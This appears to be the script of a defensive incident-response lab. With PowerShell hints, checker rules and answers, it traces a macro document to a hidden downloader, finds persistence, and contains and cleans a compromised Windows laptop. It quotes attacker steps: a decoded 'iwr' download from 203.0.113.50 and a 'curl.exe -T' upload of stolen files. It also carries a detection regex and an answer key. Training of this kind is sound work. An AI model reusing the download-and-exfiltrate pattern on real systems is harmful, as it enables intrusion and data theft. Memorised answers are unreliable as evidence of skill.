# Look
## proc > Useful lines
Start with what is running right now. Names can lie, folders rarely do. Programs belong into `C:\Windows` or `C:\Program Files`. Use the administrator window, because it sees everything.
? Ask for the path as well: `Get-Process | Select-Object Id, Name, Path`.
? Or let PowerShell leave out the normal ones: `Where-Object Path -notlike "C:\Windows\*"`.
? **winhost** runs from C:\Users\Public. Its number is 6244.
~ ans shipsync: That one is from Harbourline and lives in C:\Program Files. Look for another folder.
~ ans svchost: Look at the path. The real svchost lives in System32, and all of these do.
## conn > Useful lines
Malware wants to talk to somebody. The connection tells you to whom, and later you can search the whole company for this address.
? `Get-NetTCPConnection` can show only one process.
? `Get-NetTCPConnection -OwningProcess 6244`
? It talks to **203.0.113.50**, on port 443.
~ ans 10.20.4.112: That is this laptop. Look at RemoteAddress.
## par > The chain
Who started it? The parent has ended, so the process list cannot tell. But this laptop records each start of a program: event **4688**, with the parent and the command line. You switched that on yourself, two labs ago.
? `Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} | Format-List TimeCreated, Message`
? Find the event in which winhost.exe is the New Process. Its Creator Process is the parent.
? It was started by **powershell.exe**.
~ ans docwriter: That is one step too far back. Who started winhost.exe directly?
~ ans explorer: Look at the event in which New Process Name is winhost.exe.
## enc > Useful lines
PowerShell was started with `-w hidden` and `-enc`. You know that trick. Copy the long text behind `-enc`, decode it, and read what it was told to do.
? The text is in the event for powershell.exe, at Process Command Line. Put it into a variable: `$a = "..."`.
? `[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($a))`
? It says: iwr **http://203.0.113.50/inv**, and saves it as C:\Users\Public\winhost.exe. `iwr` is Invoke-WebRequest.
~ ans 203.0.113.50: That is the server. The task asks for the whole address, with what comes after the slash.
~ cmd /^powershell.*-e/i: Do not run it! Decode it and read.
## doc > The chain
One more step back. The parent of PowerShell is not a person but a text program. And its command line says which document it had opened.
? Look at the event before that one, with docwriter.exe.
? The document stands at the end of the command line.
? It was **invoice-7731.docm**. The m at the end means: with macros.
~ ans docwriter.exe: That is the program. Which document did it open?
## from > The chain
Now you are at the beginning. Windows has marked the document with its origin, in the stream `Zone.Identifier`.
? `Get-Content` with `-Stream Zone.Identifier`.
? `Get-Content C:\Users\mira\Downloads\invoice-7731.docm -Stream Zone.Identifier`
? It came from **invoices.example**. Now you can look for everybody else who has visited this site.
~ ans 203.0.113.50: That is where the malware came from. Where did the document come from?
# What else did they do?
## acct > The chain
The attacker worked with Mira's rights for more than an hour. A new account with administrator rights is a comfortable way back, even when the malware is gone.
? Event 4720 means that an account was created. Or compare the list of accounts with what you know.
? `Get-LocalGroupMember Administrators`, or `Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4720} | Format-List`
? It is called **svc_backup**. Backups do not need a person to sign in.
~ ans mira: Her account was used for it. What is the new one called?
## out > The chain
The worst question comes last: did something leave the company? Look at the programs that winhost itself started.
? Look at the newest event 4688. The parent is winhost.exe.
? `curl.exe -T` sends a file. The time stands above it.
? At **08:10**, d.zip was sent to the attacker. In it: the budget and the notes from the meeting.
~ ans 07:52: That is when it began. When was d.zip sent?
~ ans 08:09: Then the file was packed. When was it sent? Look at the event with curl.exe.
# Contain
## stop > Contain
You know enough, now act. First end the program, then block its address. For something that goes out, a rule needs a direction, the address of the other side, and an action.
? `Stop-Process -Id 6244` ends it.
? `New-NetFirewallRule` with `-Direction Outbound -RemoteAddress 203.0.113.50 -Action Block`.
? `Stop-Process -Name winhost`, then `New-NetFirewallRule -DisplayName "Block attacker" -Direction Outbound -RemoteAddress 203.0.113.50 -Action Block`
! Stop-Process -Name winhost
! New-NetFirewallRule -DisplayName "Block attacker" -Direction Outbound -RemoteAddress 203.0.113.50 -Action Block
~ if noproc(winhost.exe): The program has ended. Now the firewall, so that a second copy cannot call home.
~ cmd /new-netfirewallrule(?!.*outbound)/i: Without a direction, it is a rule for incoming traffic. Add `-Direction Outbound`.
~ cmd /new-netfirewallrule(?!.*block)/i: Without an action it allows. Add `-Action Block`.
# Clean
## back > Clean
A program that dies and comes back has a helper. This one is a **scheduled task**, and it even runs as SYSTEM. Its name sounds like a program you know.
? List the tasks with their authors: `Get-ScheduledTask | Select-Object TaskName, Author, State`.
? What does it run? `(Get-ScheduledTask "Tide Sync Helper").Actions`
? `Disable-ScheduledTask "Tide Sync Helper"`
! Disable-ScheduledTask "Tide Sync Helper"
~ cmd /disable-scheduledtask.*tidebrowser/i: That one keeps the browser up to date. Look at the author and at what each task runs.
## run > Clean
The second way back is in the registry, in Mira's **Run** key. Remove the value of the attacker and leave the mail program alone.
? `Get-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run`
? `Remove-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run WinHost`
! Remove-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run WinHost
~ if noregkey(HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run): You removed the whole key, with the mail program in it. Press Reset, or use `reg add` to bring Mailbox back.
## user > Clean
The third way back is the account. Lock it, and keep it for the investigation: its security ID connects it with files and events.
? An account that is deleted takes its traces with it. There is a command that only switches it off. It needs administrator rights.
? The command is `Disable-LocalUser`, followed by the name you found in event 4720.
? In PowerShell (Admin): `Disable-LocalUser svc_backup`
! Disable-LocalUser svc_backup
~ cmd /remove-localgroupmember.*svc_backup/i: Good, no more power. But the account can still sign in. Disable it, too.
## def > Clean
Event 5007 in the Defender log shows it: at 07:54, the folder of the malware was excluded from all checks. Take that back. Then Defender will find by itself what is lying there.
? `(Get-MpPreference).ExclusionPath` shows the folder.
? `Remove-MpPreference -ExclusionPath C:\Users\Public`, then `Start-MpScan`.
! Remove-MpPreference -ExclusionPath C:\Users\Public
! Start-MpScan
~ if noexc() && !mp-scan: It looks everywhere again. Now let it scan: `Start-MpScan`.
~ if mp-scan && !noexc(): Nothing found? No wonder: the folder is still excluded. `Remove-MpPreference -ExclusionPath C:\Users\Public`
# Learn
## rep > The report
Nobody will remember the details in three months. The **report** will. Open Incident Report and fill in what you have found. Each field tells you if it does not match the evidence.
? The first link of the chain was the document. Everything else followed from it.
? Data did leave: a zip file at 08:10. And every password that was typed on this laptop counts as stolen.
? The answers: a document with a macro, invoice-7731.docm, 203.0.113.50, a zip file with documents, change them from another computer, blocking macros in files from the internet.
